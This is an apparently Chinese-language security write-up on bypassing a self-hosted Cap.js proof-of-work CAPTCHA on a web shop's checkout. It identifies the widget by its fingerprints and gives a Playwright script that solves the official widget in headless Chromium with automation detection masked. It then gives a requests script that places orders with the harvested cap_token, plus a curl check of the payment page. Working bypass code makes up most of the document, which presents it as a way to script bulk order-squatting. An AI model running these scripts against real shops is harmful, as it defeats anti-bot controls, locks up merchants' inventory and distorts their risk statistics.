# 自托管 Cap.js 人机验证（PoW + instrumentation 反自动化）绕过

## 一句话
站点把 Cap.js 当前端人机验证门禁，token 在浏览器里由官方组件算出——**只要用真实浏览器跑官方组件，就能稳定拿到合法 cap_token**，门禁形同虚设，可脚本化批量下单。

## 识别（三件套指纹）
1. 页面 HTML 里有隐藏容器：
   ```html
   <div hidden id="xin-cap-checkout"
        data-config="{&quot;enabled&quot;:true,&quot;endpoint&quot;:&quot;https://cap.<domain>/<KEY>/&quot;}"></div>
   ```
2. 静态资源引用 `cap-widget-0.1.58.js`、`cap-wasm-0.0.8.wasm`、`cap-hashwx-0.0.8.wasm`。
3. 挑战端点 `POST {endpoint}challenge` 返回：
   ```json
   {"token":"<JWT>","format":2,
    "challenges":[{"c":"<hex>","d":250000,"n":65536}, ...(×4 hashwx), {"instrumentation":"<deflate-raw base64 JS>"}]}
   ```
   → 有 `format:2` + `instrumentation` 块即为带反自动化的版本。

**不要试图离线伪造 token**：instrumentation 脚本每次随机混淆，PoW 由官方 wasm 解；正确姿势是让官方组件自己在真浏览器里跑。

## 关键点：token 在哪、长什么样
- 后端下单接口要求的字段名（本例 `cap_token`）在页面 JS / 下单表单里找。
- token 格式：`<key>:<16位hex>:<30位hex>`，如 `2dde41adff:ed21d916dd5051bb:c88aae2a47d072b2223411d3838df8`（页面自身正则 `^<key>:[a-f0-9]{16}:[a-f0-9]{30}$`）。
- 一次性/短时效——取到立刻用。

## 复现步骤

### 1) 取 token（headless Chromium 内跑官方组件）
```python
# cap_solve.py
import asyncio, json, re, sys
from playwright.async_api import async_playwright

TARGET_PAGE = "https://<TARGET>/goods/<gid>"   # 带 cap-widget 的那个页面

async def main():
    async with async_playwright() as p:
        browser = await p.chromium.launch(
            executable_path="/usr/bin/chromium",
            headless=True,
            args=["--no-sandbox", "--disable-blink-features=AutomationControlled"],
        )
        ctx = await browser.new_context(
            user_agent=("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36"),
        )
        page = await ctx.new_page()
        await page.goto(TARGET_PAGE, wait_until="domcontentloaded", timeout=60000)
        await page.wait_for_timeout(1500)

        # 页面内创建 cap-widget 并 solve，结果挂到 window
        token = await <REDACTED>("""async () => {
            const cfg = document.querySelector('#xin-cap-checkout').dataset.config;
            const endpoint = JSON.parse(cfg).endpoint;
            const w = document.createElement('cap-widget');
            w.setAttribute('data-cap-api-endpoint', endpoint);
            document.body.appendChild(w);
            return await new Promise((res, rej) => {
                const t = setTimeout(() => rej('timeout'), 60000);
                w.addEventListener('solve', e => { clearTimeout(t); res(e.detail.token); });
                try { w.solve().catch(rej); } catch(err){ rej(err); }
            });
        }""")
        print(token)
        await browser.close()
        return token

if __name__ == "__main__":
    asyncio.run(main())
```
> 若站点自带可见的 cap 按钮/容器，也可直接 `await page.click(...)` 真实点击，效果等价；关键是用官方 widget 求解，不要手写 PoW。

### 2) 参照下单请求补全参数
先看页面下单表单 / XHR（DevTools 或翻 JS），拿到：`goods_id`、`sku_id`、`pay_type`、以及账号字段（本例 `email`+`password`，游客直接填即可）。

### 3) 带 token 下单
```python
# full_flow.py 的发送部分
import requests
r = requests.post("https://<TARGET>/pay/goods",
    data={
        "goods_id": "33", "num": "1", "sku_id": "35", "pay_type": "usdt",
        "mobile": "", "email": "probe@mailinator.com", "password": "<REDACTED>ef",
        "cap_token": token,
    },
    headers={"X-Requested-With": "XMLHttpRequest",
             "User-Agent": "<桌面UA>",
             "Content-Type": "application/x-www-form-urlencoded"},
    timeout=20)
print(r.status_code, r.text)   # 期望 {"code":200,"url":"https://<pay-host>/Pay?Id=...","mode":"jump"}
```

### 4) 跟到收银台（验证订单真实落地）
```bash
curl -sk --noproxy '*' "<url 上一步返回的收银台地址>" | grep -Eo '地址|USDT|订单编号|channel[0-9]'
```

## 判据（区分"真绕过" vs "碰巧"）
| 条件 | 结论 |
|---|---|
| 不带 cap_token / 带乱填 token → `code:400 人机验证失败或已过期` | 门禁存在 |
| 带真实 solve 得到的 token → `code:200` 且返回收银台/订单号 | **绕过成立** |
| 两轮独立 token 均 code:200 | 可稳定批量，非偶发 |

## 失败常见原因
- **纯 requests 拿不到 token**：instrumentation 反自动化检查会因为无浏览器环境失败 → 必须真 headless Chromium（且别用 `--headless=old` 之类的指纹特征过强模式）。
- **token 过期**：从 solve 到 POST 超过时效即 `400 已过期`，取完立刻用。
- **字段名不对**：有的站叫 `capToken`/`captcha_token`，从表单/JS 里确认。
- **注入的 load 顺序**：widget 脚本未加载完就 `new cap-widget` 会静默失败；等 `customElements.get('cap-widget')` 再创建。
- **代理/fake-ip 劫持**：本机有代理时加 `--noproxy '*'` 或 `--resolve` 钉源站。

## 影响与边界
- 影响：门禁可被脚本化通过 → 匿名批量占单/刷下单、消耗库存锁定（占单）、对风控统计与库存造成干扰。
- **边界：订单需真实链上付款才会发码**，本漏洞本身**不产出兑换凭证/不产生资金损失**（除非另有回调/置单类缺陷配合）。诚实标注到此层。

## 落盘（本次实测）
/opt/artex/data/tasks/6/gift/xinstore/{cap_solve.py, full_flow.py, lookup.py, chal.json, tokenpay.html}